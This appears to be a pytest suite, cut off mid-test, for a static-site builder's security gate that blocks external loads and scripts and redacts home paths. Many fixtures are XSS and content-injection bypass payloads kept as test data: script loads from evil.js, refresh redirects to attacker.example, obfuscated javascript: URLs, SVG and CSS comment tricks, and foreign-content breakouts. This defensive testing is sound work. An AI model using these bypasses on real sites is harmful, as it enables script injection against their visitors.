"""Tests for the public-site builder: the same-origin gate and the publication changes."""
import hashlib
import importlib.util
import json
import shutil
import subprocess
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parent.parent
_spec = importlib.util.spec_from_file_location("build_public_site", REPO / "scripts/build_public_site.py")
bps = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(bps)

CSP = bps.csp()
INLINE = "document.getElementById('seed').addEventListener('change',e=>{})"
INLINE_HASH = bps.script_hash(INLINE)
REPORT = "reports/r/index.html"


def page(body="", head="", hashes=(), csp=None):
    policy = bps.csp(hashes) if csp is None else csp
    return (
        '<!doctype html><html lang="en"><head><meta charset="utf-8">'
        f'<meta http-equiv="Content-Security-Policy" content="{policy}">'
        '<meta name="referrer" content="strict-origin-when-cross-origin">'
        f"<title>t</title>{head}</head><body>{body}</body></html>"
    )


@pytest.fixture
def site(tmp_path):
    """A small built site that passes the gate, like the real hub."""
    root = tmp_path / "site"
    (root / "assets").mkdir(parents=True)
    (root / "reports/r").mkdir(parents=True)
    (root / ".nojekyll").touch()
    (root / "index.html").write_text(page(
        head=(
            f'<link rel="canonical" href="{bps.SITE_URL}">'
            '<link rel="icon" href="assets/favicon.svg"><link rel="stylesheet" href="assets/site.css">'
            '<script src="assets/site.js" defer></script>'
        ),
        body=(
            '<a href="https://github.com/kudratsingh/physical-ai-foundations">GitHub</a>'
            '<img src="assets/favicon.svg" alt="">'
            '<video controls muted><source src="reports/r/v.mp4" type="video/mp4"></video>'
            '<div style="background: url(assets/favicon.svg)"></div>'
        ),
    ))
    (root / "assets/site.js").write_text('"use strict";\nfetch("project-data.json").then(r => r.json());\n')
    (root / "assets/site.css").write_text("body{background:url('favicon.svg')}\n")
    (root / "assets/favicon.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>\n')
    (root / REPORT).write_text(page(body=f"<select id=seed></select><script>{INLINE}</script>", hashes=[INLINE_HASH]))
    (root / "reports/r/v.mp4").write_bytes(b"\x00\x00\x00\x18ftypisom" + bytes(range(256)))
    (root / "reports/r/data.json").write_text('{"command": ["~/proj/.venv/bin/python"]}\n')
    (root / "project-data.json").write_text("{}\n")
    return root


def gate(root):
    bps.check_site(root, {REPORT: {INLINE_HASH}})


def git(repo, *args):
    return subprocess.run(
        ["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@example.invalid",
         "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null", *args],
        check=True, capture_output=True, text=True,
    ).stdout


def commit_all(repo):
    """Commit everything in `repo` (creating it if needed) and return the commit SHA."""
    if not (repo / ".git").exists():
        git(repo, "init", "-q")
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "--allow-empty", "-m", "snapshot")
    return git(repo, "rev-parse", "HEAD").strip()


def snapshot(repo, commit, directory="evidence/study"):
    return bps.snapshot_tree(repo, commit, directory)


def test_clean_site_passes(site):
    gate(site)


def test_inline_allowlist_is_explicit(site):
    with pytest.raises(ValueError, match="inline allowlist"):
        bps.check_site(site, {})


EXTERNAL = ["https://cdn.example.com/x", "//cdn.example.com/x", "http://cdn.example.com/x", " \\\\cdn.example.com/x",
            "data:image/png;base64,AAAA"]


@pytest.mark.parametrize("url", EXTERNAL)
@pytest.mark.parametrize("markup", [
    '<script src="{u}"></script>',
    '<link rel="stylesheet" href="{u}">',
    '<link rel="modulepreload" href="{u}">',
    '<link rel="icon" href="{u}">',
    '<iframe src="{u}"></iframe>',
    '<frame src="{u}">',
    '<object data="{u}"></object>',
    '<embed src="{u}">',
    '<img src="{u}" alt="">',
    '<img srcset="a.png 1x, {u} 2x" alt="">',
    '<video src="{u}"></video>',
    '<video poster="{u}"></video>',
    '<audio src="{u}"></audio>',
    '<video><source src="{u}"></video>',
    '<video><track src="{u}"></video>',
    '<form action="{u}"></form>',
    '<button formaction="{u}">x</button>',
    '<input type="image" src="{u}">',
    '<svg><image href="{u}"/></svg>',
    '<svg><image xlink:href="{u}"/></svg>',
])
def test_element_source_with_scheme_or_host_fails(site, markup, url):
    (site / "index.html").write_text(page(body=markup.format(u=url)))
    with pytest.raises(ValueError, match="scheme or host"):
        gate(site)


def test_external_anchor_links_stay_allowed(site):
    (site / "index.html").write_text(page(body='<a href="https://example.org/">x</a><a href="//example.org/">y</a>'))
    gate(site)


def test_canonical_must_name_this_site(site):
    (site / "index.html").write_text(page(head='<link rel="canonical" href="https://example.org/">'))
    with pytest.raises(ValueError, match="scheme or host"):
        gate(site)


CSS_URLS = [
    "body{background:url(https://cdn.example.com/a.png)}",
    "body{background:url('//cdn.example.com/a.png')}",
    'body{background:url("http://cdn.example.com/a.png")}',
]
CSS_IMPORTS = ["@import 'https://fonts.example.com/a.css';", '@import url("//fonts.example.com/a.css");']


@pytest.mark.parametrize("css", CSS_URLS + CSS_IMPORTS)
@pytest.mark.parametrize("where", ["file", "style element"])
def test_css_url_or_import_with_scheme_or_host_fails(site, css, where):
    if where == "file":
        (site / "assets/site.css").write_text(css)
    else:
        (site / "index.html").write_text(page(head=f"<style>{css}</style>"))
    with pytest.raises(ValueError, match="CSS"):
        gate(site)


@pytest.mark.parametrize("css", CSS_URLS)
def test_css_url_in_style_attribute_fails(site, css):
    declaration = css[css.index("{") + 1:-1].replace('"', "'")
    (site / "index.html").write_text(page(body=f'<div style="{declaration}"></div>'))
    with pytest.raises(ValueError, match="CSS"):
        gate(site)


@pytest.mark.parametrize("js", [
    'fetch("https://api.example.com/x")',
    "fetch('//api.example.com/x')",
    "fetch(`http://api.example.com/x`)",
    'import("https://cdn.example.com/m.js")',
    "importScripts('https://cdn.example.com/w.js')",
    'import x from "https://cdn.example.com/m.js"',
])
def test_js_loads_with_scheme_or_host_fail(site, js):
    (site / "assets/site.js").write_text(js + "\n")
    with pytest.raises(ValueError, match="scheme or host|forbidden in served JavaScript|fetch\\(\\)"):
        gate(site)


def test_unlisted_inline_script_fails_even_when_csp_allows_it(site):
    other = "window.x = 1"
    (site / "index.html").write_text(page(body=f"<script>{other}</script>", hashes=[bps.script_hash(other)]))
    with pytest.raises(ValueError, match="inline allowlist"):
        gate(site)


def test_edited_allowlisted_script_fails(site):
    edited = INLINE + ";"
    (site / REPORT).write_text(page(body=f"<script>{edited}</script>", hashes=[bps.script_hash(edited)]))
    with pytest.raises(ValueError, match="inline allowlist"):
        gate(site)


@pytest.mark.parametrize("src", ["assets/other.js", "reports/r/site.js", "/assets/site.js"])
def test_script_src_other_than_site_js_fails(site, src):
    (site / "index.html").write_text(page(head=f'<script src="{src}"></script>'))
    with pytest.raises(ValueError, match="other than assets/site.js"):
        gate(site)


@pytest.mark.parametrize("name", ["assets/extra.js", "reports/r/app.mjs", "reports/r/x.cjs", "assets/SITE2.JS"])
def test_extra_script_files_fail(site, name):
    (site / name).write_text("1\n")
    with pytest.raises(ValueError, match="script file other than"):
        gate(site)


def test_svg_with_script_fails(site):
    (site / "assets/favicon.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><script>1</script></svg>')
    with pytest.raises(ValueError, match="<script> in an SVG image"):
        gate(site)


@pytest.mark.parametrize("api", bps.FORBIDDEN_APIS)
@pytest.mark.parametrize("where", ["site.js", "html"])
def test_forbidden_apis_fail(site, api, where):
    snippet = f"const x = 1; /* {api} */"
    if where == "site.js":
        (site / "assets/site.js").write_text(snippet + "\n")
    else:
        (site / "index.html").write_text(page(body=f"<p>{snippet}</p>"))
    with pytest.raises(ValueError, match="forbidden API"):
        gate(site)


@pytest.mark.parametrize("name", ["reports/r/data.json", "reports/r/notes.md", "reports/r/run.py", "index.html"])
@pytest.mark.parametrize("path", ["/Users/someone/x", "/home/someone/x", "C:\\Users\\someone\\x"])
def test_home_paths_in_served_text_fail(site, name, path):
    if name.endswith(".html"):
        (site / name).write_text(page(body=f"<p>{path}</p>"))
    else:
        (site / name).write_text(json.dumps({"p": path}) + "\n")
    with pytest.raises(ValueError, match="/Users/ or /home/"):
        gate(site)


@pytest.mark.parametrize("html", [
    page().replace('<meta http-equiv="Content-Security-Policy" content="' + CSP + '">', ""),
    page(csp=CSP.replace("script-src 'self'", "script-src 'self' https:")),
    page().replace('<meta name="referrer" content="strict-origin-when-cross-origin">', ""),
    page(head=f'<meta http-equiv="Content-Security-Policy" content="{CSP}">'),
    '<!doctype html><html><head><meta name="viewport" content="x"><meta charset="utf-8">'
    f'<title>t</title><meta http-equiv="Content-Security-Policy" content="{CSP}">'
    '<meta name="referrer" content="strict-origin-when-cross-origin"></head></html>',
])
def test_pages_need_the_csp_and_referrer_meta(site, html):
    (site / "index.html").write_text(html)
    with pytest.raises(ValueError, match="CSP meta|referrer"):
        gate(site)


@pytest.mark.parametrize("markup", ['<img src="a.png" onerror="x()" alt="">', '<a href="javascript:x()">x</a>'])
def test_inline_handlers_and_javascript_urls_fail(site, markup):
    (site / "index.html").write_text(page(body=markup))
    with pytest.raises(ValueError, match="event handler|javascript:"):
        gate(site)


def test_hidden_files_fail(site):
    (site / "reports/r/.env").write_text("X=1\n")
    with pytest.raises(ValueError, match="hidden file"):
        gate(site)


def test_gate_reports_every_problem(site):
    (site / "assets/extra.js").write_text("1\n")
    (site / "reports/r/data.json").write_text('"/home/someone/x"\n')
    with pytest.raises(ValueError) as error:
        gate(site)
    assert "assets/extra.js" in str(error.value) and "reports/r/data.json" in str(error.value)


@pytest.mark.parametrize("before, after", [
    ('"/Users/alice/Robotics/repo/.venv/bin/python"', '"~/Robotics/repo/.venv/bin/python"'),
    ("cd /home/bob/work && run", "cd ~/work && run"),
    ("home is /Users/alice", "home is ~"),
    ("a/home/bob/x and /usr/local/bin", "a/home/bob/x and /usr/local/bin"),
    ("https://example.org/home/x", "https://example.org/home/x"),
])
def test_redact_home_paths(before, after):
    assert bps.redact_home_paths(before)[0] == after


def test_publish_report_records_both_hashes_for_changed_files(tmp_path):
    repo = tmp_path / "research"
    origin = repo / "evidence/study"
    origin.mkdir(parents=True)
    raw_html = f'<!doctype html><html lang="en"><meta charset="utf-8"><title>r</title><script>{INLINE}</script></html>'
    raw_json = '{"command": ["/Users/alice/repo/.venv/bin/python", "-m", "x"]}\n'
    video = b"\x00\x00\x00\x18ftypisom" + bytes(range(256))
    (origin / "index.html").write_text(raw_html)
    (origin / "data_provenance.json").write_text(raw_json)
    (origin / "clean.json").write_text('{"ok": true}\n')
    (origin / "video.mp4").write_bytes(video)
    commit = commit_all(repo)
    output = tmp_path / "site"
    (output / "assets").mkdir(parents=True)
    (output / "assets/favicon.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"></svg>\n')

    records = {r["path"]: r for r in bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))}

    def digest(data):
        return hashlib.sha256(data).hexdigest()

    data = records["reports/r/data_provenance.json"]
    published = (output / "reports/r/data_provenance.json").read_bytes()
    assert data["sha256"] == digest(raw_json.encode()) and data["bytes"] == len(raw_json)
    assert data["published_sha256"] == digest(published) and data["published_bytes"] == len(published)
    assert data["changes"] == [bps.HOME_REDACTION]
    assert json.loads(published)["command"][0] == "~/repo/.venv/bin/python"

    html = records["reports/r/index.html"]
    page_text = (output / "reports/r/index.html").read_text()
    assert html["sha256"] == digest(raw_html.encode())
    assert html["published_sha256"] == digest(page_text.encode())
    assert html["changes"] == [bps.META_INJECTION]
    assert page_text.startswith(
        '<!doctype html><html lang="en"><meta charset="utf-8">'
        f'<meta http-equiv="Content-Security-Policy" content="{bps.csp([INLINE_HASH])}">'
        '<meta name="referrer" content="strict-origin-when-cross-origin">'
        '<link rel="icon" type="image/svg+xml" href="../../assets/favicon.svg">'
    )
    assert f"script-src 'self' '{INLINE_HASH}';" in page_text

    for name, raw in (("clean.json", b'{"ok": true}\n'), ("video.mp4", video)):
        record = records[f"reports/r/{name}"]
        assert record == {"path": f"reports/r/{name}", "sha256": digest(raw), "bytes": len(raw)}
        assert (output / "reports/r" / name).read_bytes() == raw

    bps.check_site(output, {REPORT: {INLINE_HASH}})


def test_injection_needs_a_charset_anchor():
    with pytest.raises(ValueError, match="meta charset"):
        bps.inject_meta("<html><title>x</title></html>", set(), "favicon.svg")


def test_committed_hub_pages_pass_the_gate(tmp_path):
    root = tmp_path / "site"
    root.mkdir()
    for name in ("index.html", "so101.html"):
        shutil.copy2(REPO / "docs" / name, root / name)
    shutil.copytree(REPO / "docs/assets", root / "assets")
    bps.check_site(root)


def test_hub_pages_carry_the_csp_the_gate_expects():
    for name in ("index.html", "so101.html"):
        text = (REPO / "docs" / name).read_text()
        assert f'<meta http-equiv="Content-Security-Policy" content="{CSP}">' in text


def test_inline_allowlist_matches_report_pages_only():
    assert set(bps.INLINE_SCRIPTS) == {
        "reports/retention-strength/index.html", "reports/teacher-retention/index.html",
    }


@pytest.mark.slow
def test_real_build_from_the_pinned_snapshot_passes(tmp_path):
    """Build the published site exactly as the Pages workflow does."""
    commit = json.loads((REPO / "docs/project.json").read_text())["source_commit"]
    if subprocess.run(["git", "-C", str(REPO), "cat-file", "-e", f"{commit}^{{commit}}"],
                      capture_output=True).returncode:
        pytest.skip("research snapshot commit is not in this clone")
    source = tmp_path / "source"
    subprocess.run(["git", "-C", str(REPO), "worktree", "add", "--detach", "--quiet", str(source), commit],
                   check=True)
    try:
        bps.build(source, tmp_path / "site")
    finally:
        subprocess.run(["git", "-C", str(REPO), "worktree", "remove", "--force", str(source)], check=True)
    provenance = json.loads((tmp_path / "site/provenance.json").read_text())
    changed = [r for r in provenance["report_files"] if "changes" in r]
    assert provenance["research_source_commit"] == commit
    assert provenance["report_files_changed_for_publication"] == len(changed)
    assert {r["path"] for r in changed if bps.HOME_REDACTION in r["changes"]} == {
        "reports/pickcube-baselines/data_provenance.json",
    }


# Gate bypasses found in review. Each case passed the first version of the gate.

PROBE = '<script>self.x = 1</script><script src="https://cdn.example.com/x.js"></script>'


@pytest.mark.parametrize("name, data", [
    ("index.html", page(body="<!-- \xff -->" + PROBE).encode("latin-1")),
    ("index.html", page(body="<!-- \x00 -->" + PROBE).encode()),
    ("assets/site.js", b'//\x00\nfetch("https://cdn.example.com/")\n'),
    ("assets/favicon.svg", '<svg xmlns="http://www.w3.org/2000/svg"><!-- \xff --><script>1</script></svg>'.encode("latin-1")),
    ("reports/r/u.html", "<script>self.x = 1</script>".encode("utf-16")),
    ("reports/r/notes.md", "path /Users/someone/x \xe9".encode("latin-1")),
])
def test_text_files_must_be_utf8_without_nul(site, name, data):
    (site / name).write_bytes(data)
    with pytest.raises(ValueError, match="not UTF-8 or contains a NUL byte"):
        gate(site)


@pytest.mark.parametrize("name", [
    "reports/r/x.xhtml", "reports/r/x.xht", "reports/r/x.xml", "reports/r/x.shtml", "reports/r/x.htm",
    "reports/r/x.txt", "reports/r/x.wasm", "reports/r/README",
])
def test_suffixes_outside_the_allowlist_fail(site, name):
    (site / name).write_text('<html xmlns="http://www.w3.org/1999/xhtml"><body><script>self.x = 1</script></body></html>')
    with pytest.raises(ValueError, match="is not one this site serves"):
        gate(site)


@pytest.mark.parametrize("name", ["reports/r/v.mp4", "reports/r/p.png", "reports/r/d.jsonl.gz"])
def test_binary_files_must_match_their_suffix(site, name):
    (site / name).write_bytes(page(body="<script>self.x = 1</script>").encode())
    with pytest.raises(ValueError, match="content is not a"):
        gate(site)


def test_home_paths_inside_gzip_data_fail(site):
    import gzip
    (site / "reports/r/clean.jsonl.gz").write_bytes(gzip.compress(b'{"ok": true}\n' * 1000))
    gate(site)
    (site / "reports/r/d.jsonl.gz").write_bytes(gzip.compress(b'{"a": 1}\n' * 200000 + b'{"p": "/Users/someone/x"}\n'))
    with pytest.raises(ValueError, match="inside the gzip data"):
        gate(site)


def test_truncated_gzip_fails(site):
    import gzip
    (site / "reports/r/d.jsonl.gz").write_bytes(gzip.compress(b'{"a": 1}\n' * 1000)[:40])
    with pytest.raises(ValueError, match="not a readable gzip file"):
        gate(site)


@pytest.mark.parametrize("path", ["/users/someone/x", "%2FUsers%2Fsomeone%2Fx", "file:///Users/someone/x"])
def test_other_home_path_forms_fail(site, path):
    (site / "reports/r/data.json").write_text(json.dumps({"p": path}) + "\n")
    with pytest.raises(ValueError, match="/Users/ or /home/"):
        gate(site)


def test_lowercase_home_paths_are_redacted():
    assert bps.redact_home_paths('"/users/alice/x"')[0] == '"~/x"'


METAS = (
    f'<meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="{CSP}">'
    '<meta name="referrer" content="strict-origin-when-cross-origin">'
)


@pytest.mark.parametrize("html", [
    f"<!doctype html><html><p>x</p>{METAS}<p>y</p></html>",  # head closed by body content: CSP ignored
    f"<!doctype html><html><head><noscript>{METAS}</noscript></head><body></body></html>",
    f"<!doctype html><html><head><title>{METAS}</title></head><body></body></html>",
    f"<!doctype html><html><head><title>t</title>{METAS}</head><body></body></html>",
    f"<html><head>{METAS}</head><body></body></html>",  # no doctype
    f"<p>x</p><!doctype html><html><head>{METAS}</head></html>",
    METAS.replace("><meta http", '><meta name="viewport" content="x"><meta http')
    .join(["<!doctype html><html><head>", "</head></html>"]),
])
def test_csp_meta_must_open_the_head(site, html):
    (site / "index.html").write_text(html)
    with pytest.raises(ValueError, match="must begin with <!doctype html>"):
        gate(site)


def test_csp_meta_may_follow_whitespace_and_html_and_head_tags(site):
    (site / "index.html").write_text(
        '<!DOCTYPE html>\n<html lang="en">\n<head>\n  <meta charset="utf-8" />\n'
        f'  <meta http-equiv="Content-Security-Policy" content="{CSP}">\n'
        '  <meta name="referrer" content="strict-origin-when-cross-origin">\n<title>t</title></head><body></body></html>'
    )
    gate(site)


@pytest.mark.parametrize("markup, message", [
    ('<base href="/other-repo/">', "<base> is not allowed"),
    ('<iframe srcdoc="&lt;script&gt;self.x=1&lt;/script&gt;"></iframe>', "srcdoc attribute"),
    ("<noscript><p>x</p></noscript>", "<noscript> is not allowed"),
    ('<meta http-equiv="refresh" content="0;url=https://example.org/">', "http-equiv> other than the CSP"),
    ('<svg><a><set attributeName="href" to="javascript:alert(1)"/></a></svg>', "<set> is not allowed"),
])
def test_markup_the_gate_cannot_vouch_for_fails(site, markup, message):
    (site / "index.html").write_text(page(body=markup))
    with pytest.raises(ValueError, match=message):
        gate(site)


def test_base_before_the_charset_fails(site):
    (site / "index.html").write_text(page().replace("<head>", '<head><base href="/other-repo/">'))
    with pytest.raises(ValueError, match="<base> is not allowed"):
        gate(site)


@pytest.mark.parametrize("markup", [
    '<!--> <script src="/other-repo/x.js"></script> -->',
    '<!---> <script src="/other-repo/x.js"></script> -->',
    '<!-- x --!> <script src="/other-repo/x.js"></script> -->',
    '<![CDATA[ x > <script src="/other-repo/x.js"></script> ]]>',
])
def test_comment_forms_read_differently_by_browsers_fail(site, markup):
    (site / "index.html").write_text(page(body=markup))
    with pytest.raises(ValueError, match="read differently by browsers"):
        gate(site)


def test_raw_script_tags_must_match_the_parsed_page(site):
    (site / "index.html").write_text(page(body='<p title="<script src=/other-repo/x.js>">x</p>'))
    with pytest.raises(ValueError, match="more <script> tags than the parsed page"):
        gate(site)


@pytest.mark.parametrize("href", ["java&#9;script:alert(1)", "java\nscript:alert(1)", " JAVASCRIPT:alert(1)"])
def test_javascript_urls_with_stripped_characters_fail(site, href):
    (site / "index.html").write_text(page(body=f'<a href="{href}">x</a>'))
    with pytest.raises(ValueError, match="javascript: URL"):
        gate(site)


SVG = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg">{}</svg>'


@pytest.mark.parametrize("svg, message", [
    (SVG.format("<s:script>self.x=1</s:script>"), "<script> in an SVG image"),
    (SVG.format('<foreignObject><h:script xmlns:h="http://www.w3.org/1999/xhtml">1</h:script></foreignObject>'),
     "outside the SVG namespace"),
    ('<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x "&#60;script&#62;1&#60;/script&#62;">]>'
     '<svg xmlns="http://www.w3.org/2000/svg">&x;</svg>', "DOCTYPE, ENTITY"),
    ('<?xml-stylesheet type="text/xsl" href="x.xsl"?><svg xmlns="http://www.w3.org/2000/svg"/>', "processing instruction"),
    ('<svg xmlns="http://www.w3.org/2000/svg" xmlns:q="http://www.w3.org/1999/xlink">'
     '<image q:href="https://cdn.example.com/a.png"/></svg>', "scheme or host"),
    (SVG.format('<a><set attributeName="href" to="javascript:alert(1)"/></a>'), "<set> is not allowed"),
    (SVG.format('<a href="java&#10;script:alert(1)"><text>x</text></a>'), "javascript: URL"),
    (SVG.format('<rect s:onclick="x()"/>'), "inline event handler"),
    ('<svg xmlns="http://www.w3.org/2000/svg"><rect></svg>', "not well-formed"),
])
def test_svg_bypasses_fail(site, svg, message):
    (site / "assets/favicon.svg").write_text(svg)
    with pytest.raises(ValueError, match=message):
        gate(site)


@pytest.mark.parametrize("css", [
    '@import/**/"https://cdn.example.com/x.css";',
    "body{background:url(\\68ttps://cdn.example.com/x.png)}",
    'body{background-image:image-set("https://cdn.example.com/x.png" 1x)}',
])
def test_css_obfuscated_urls_fail(site, css):
    (site / "assets/site.css").write_text(css)
    with pytest.raises(ValueError, match="CSS"):
        gate(site)


@pytest.mark.parametrize("js", [
    'import("/other-repo/x.js")',
    'new Worker("/other-repo/w.js")',
    'navigator.sendBeacon("https://api.example.com/", "x")',
    'new WebSocket("wss://api.example.com/")',
    'new EventSource("/x")',
    "new XMLHttpRequest()",
    'fetch(new URL("https://api.example.com/"))',
    'fetch(/*x*/"https://api.example.com/")',
    'fetch(url)',
    'setTimeout("x()")',
    "(()=>{}).constructor('return 1')()",
    'window.open("https://example.org/")',
    'top.location = "https://example.org/"',
])
def test_js_lint_rules_fail(site, js):
    (site / "assets/site.js").write_text(js + "\n")
    with pytest.raises(ValueError, match="forbidden in served JavaScript|fetch\\(\\)"):
        gate(site)


def test_publish_report_rejects_undecodable_text(tmp_path):
    repo = tmp_path / "research"
    origin = repo / "evidence/study"
    origin.mkdir(parents=True)
    (origin / "index.html").write_bytes(b'<!doctype html><meta charset="utf-8"><!-- \xff --><script>1</script>')
    commit = commit_all(repo)
    output = tmp_path / "site"
    output.mkdir()
    with pytest.raises(ValueError, match="not UTF-8"):
        bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))


@pytest.mark.parametrize("html", [
    '<!doctype html><html><p>x</p><meta charset="utf-8"></html>',
    '<!doctype html><html><head><noscript><meta charset="utf-8"></noscript></head></html>',
    '<html><meta charset="utf-8"></html>',
])
def test_injection_only_at_the_start_of_the_head(html):
    with pytest.raises(ValueError, match="must begin with <!doctype html>"):
        bps.inject_meta(html, set(), "favicon.svg")


# Round 3: every bypass from the second review, plus the publication check
# (pins, the research commit, files added outside the copy).

EVIL_JS = "/other-site/evil.js"
DECOY = '<a:b:script src="assets/site.js"></a:b:script>'
RAW_TEXT = ["style", "title", "textarea", "xmp", "iframe", "noembed", "noframes"]


@pytest.mark.parametrize("markup", [
    f'<svg><script src="assets/site.js" href="{EVIL_JS}"></script></svg>',
    f'<svg><script src="assets/site.js" xlink:href="{EVIL_JS}"></script></svg>',
    f'<svg><script href="{EVIL_JS}"></script></svg>',
    f'<svg><script xlink:href="{EVIL_JS}">{INLINE}</script></svg>',
    f'<script href="{EVIL_JS}">{INLINE}</script>',
])
def test_script_href_is_a_load_source(site, markup):
    (site / "index.html").write_text(page(body=markup, hashes=[INLINE_HASH]))
    with pytest.raises(ValueError, match="href or xlink:href on <script>"):
        bps.check_site(site, {"index.html": {INLINE_HASH}})


@pytest.mark.parametrize("foreign", ["svg", "math"])
@pytest.mark.parametrize("raw", RAW_TEXT + ["plaintext"])
def test_raw_text_inside_foreign_content_fails(site, foreign, raw):
    hidden = f"<p><script src={EVIL_JS}></script>"
    (site / "index.html").write_text(page(body=f"{DECOY}<{foreign}><{raw}>{hidden}</{raw}></{foreign}>"))
    with pytest.raises(ValueError, match="after an inline <svg> or <math>"):
        gate(site)


@pytest.mark.parametrize("decoy", [DECOY, '<a!:script src="assets/site.js"></a!:script>'])
def test_namespaced_script_decoy_fails(site, decoy):
    (site / "index.html").write_text(page(body=decoy))
    with pytest.raises(ValueError, match="namespaced element"):
        gate(site)


def test_raw_script_counter_sees_any_prefix():
    assert len(bps.SCRIPT_TAG.findall("<a:b:script> <a!:script> <x:y:z:SCRIPT/> <script>")) == 4


@pytest.mark.parametrize("hidden", [
    '<meta http-equiv=refresh content=0;url=https://attacker.example/>',
    '<p><meta http-equiv="refresh" content="0;url=https://evil.example/">',
    '<p><meta name="referrer" content="unsafe-url">',
    '<p><link rel="preconnect" href="https://evil.example">',
    '<img src=x onerror="alert(1)">',
])
@pytest.mark.parametrize("wrapper", ["<svg><style>{}</style></svg>", "<math><style>{}</style></math>",
                                     "<svg><title>{}</title></svg>"])
def test_markup_hidden_by_foreign_content_breakout_fails(site, hidden, wrapper):
    (site / "index.html").write_text(page(body=wrapper.format(hidden)))
    with pytest.raises(ValueError, match="after an inline <svg> or <math>"):
        gate(site)


def test_foreign_content_without_raw_text_passes(site):
    (site / "index.html").write_text(page(body='<svg viewBox="0 0 4 4"><rect width="4" height="4"/></svg><p>x</p>'))
    gate(site)


@pytest.mark.parametrize("src, depth", [
    (r"../../assets/x\..\..\..\other-site\y.js\z/../site.js", 2),
    (r"..\..\other-site/evil.js", 2),
    ("../../assets%2f..%2f..%2fother-site%2fsite.js", 2),
    ("../../assets/site&#92;.js", 2),
    ("/\tother-site/evil.js", 0),
    ("assets/site.js\x0b", 0),
    ("../../../site/assets/site.js", 2),  # the output directory is named site: leaves the URL prefix
    ("../site/assets/site.js", 0),
])
def test_script_src_must_resolve_to_site_js_as_a_url(site, src, depth):
    rel = REPORT if depth else "index.html"
    (site / rel).write_text(page(body=f'<script src="{src}"></script>'))
    with pytest.raises(ValueError, match="other than assets/site.js"):
        bps.check_site(site, {})


def test_report_page_may_load_site_js(site):
    (site / REPORT).write_text(page(body='<script src="../../assets/site.js"></script>'))
    bps.check_site(site, {})


@pytest.mark.parametrize("markup, message", [
    (f'<script xlink:src="assets/site.js" src="{EVIL_JS}"></script>', "namespaced attribute on <script>"),
    (f'<script a:src="assets/site.js" src="{EVIL_JS}"></script>', "namespaced attribute on <script>"),
    (f'<script src="{EVIL_JS}" x:src="assets/site.js"></script>', "namespaced attribute on <script>"),
    (f'<script src="assets/site.js" src="{EVIL_JS}"></script>', "duplicate attribute on <script>"),
    ('<link rel="icon" href="assets/favicon.svg" href="https://cdn.example.com/x">', "duplicate attribute on <link>"),
    ('<meta name="referrer" content="unsafe-url" content="strict-origin-when-cross-origin">',
     "duplicate attribute on <meta>"),
])
def test_namespaced_or_duplicate_load_attributes_fail(site, markup, message):
    (site / "index.html").write_text(page(body=markup))
    with pytest.raises(ValueError, match=message):
        gate(site)


SVG_ATTR = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">{}</svg>'
EXT = "https://evil.example"


@pytest.mark.parametrize("element", [
    f'<rect fill="url({EXT}/p.svg#g)"/>',
    f'<rect stroke="url({EXT}/p.svg#g)"/>',
    f'<rect mask="url({EXT}/m.svg#m)"/>',
    f'<rect clip-path="url({EXT}/c.svg#c)"/>',
    f'<rect filter="url({EXT}/f.svg#f)"/>',
    f'<path d="M0 0L9 9" marker-start="url({EXT}/k.svg#k)"/>',
    f'<path marker-end="url(\'{EXT}/k.svg#k\')"/>',
    f'<rect cursor="url({EXT}/c.png), auto"/>',
    f'<rect fill="u\\72l({EXT}/p.svg#g)"/>',
    f'<rect data-x="url({EXT}/p.svg)"/>',
])
@pytest.mark.parametrize("where", ["svg file", "inline svg"])
def test_url_in_svg_presentation_attributes_fails(site, element, where):
    if where == "svg file":
        (site / "assets/favicon.svg").write_text(SVG_ATTR.format(element))
    else:
        (site / "index.html").write_text(page(body=f"<svg>{element}</svg>"))
    with pytest.raises(ValueError, match="CSS url\\(\\) with a scheme or host"):
        gate(site)


def test_same_document_url_references_stay_allowed(site):
    (site / "assets/favicon.svg").write_text(SVG_ATTR.format(
        '<defs><linearGradient id="g"/><marker id="m"/></defs>'
        '<rect fill="url(#g)" stroke="url(\'#g\')" marker-end="url(#m)" mask="url(#g)"/>'))
    gate(site)


@pytest.mark.parametrize("element", [
    f'<linearGradient id="g" href="{EXT}/g.svg#g"/>',
    f'<radialGradient id="g" xlink:href="{EXT}/g.svg#g"/>',
    f'<pattern id="p" xlink:href="{EXT}/g.svg#p"/>',
    f'<filter id="f" href="{EXT}/g.svg#f"/>',
    f'<text><textPath href="{EXT}/t.svg#p">x</textPath></text>',
    f'<mpath href="{EXT}/t.svg#p"/>',
    f'<cursor xlink:href="{EXT}/c.png"/>',
    f'<font-face><font-face-src><font-face-uri xlink:href="{EXT}/f.svg#f"/></font-face-src></font-face>',
    f'<g href="{EXT}/x.svg"/>',
])
def test_svg_href_on_any_element_but_a_fails(site, element):
    (site / "assets/favicon.svg").write_text(SVG_ATTR.format(element))
    with pytest.raises(ValueError, match="scheme or host"):
        gate(site)


@pytest.mark.parametrize("href", ["data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;",
                                  "data:image/svg+xml,&lt;svg onload=%22alert(1)%22/&gt;"])
def test_svg_data_links_fail(site, href):
    (site / "assets/favicon.svg").write_text(SVG_ATTR.format(f'<a href="{href}"><text>x</text></a>'))
    with pytest.raises(ValueError, match="data: URL"):
        gate(site)


COMMENT_TRICKS = [
    'text{font-family:"/*"}@font-face{font-family:q;src:url(https://evil.example/f.woff)}.z{content:"*/"}',
    ".a{x:\\/*}rect{cursor:url(https://evil.example/c.png),auto}.b{y:*/}",
    "a{font-family:'/*'} b{background:url(https://evil.example/b.png)} c{content:'*/'}",
    '@import "https:\\\n//evil.example/a.css";',
]


@pytest.mark.parametrize("css", COMMENT_TRICKS)
@pytest.mark.parametrize("where", ["css file", "svg style", "svg cdata"])
def test_css_comment_stripping_is_token_aware(site, css, where):
    if where == "css file":
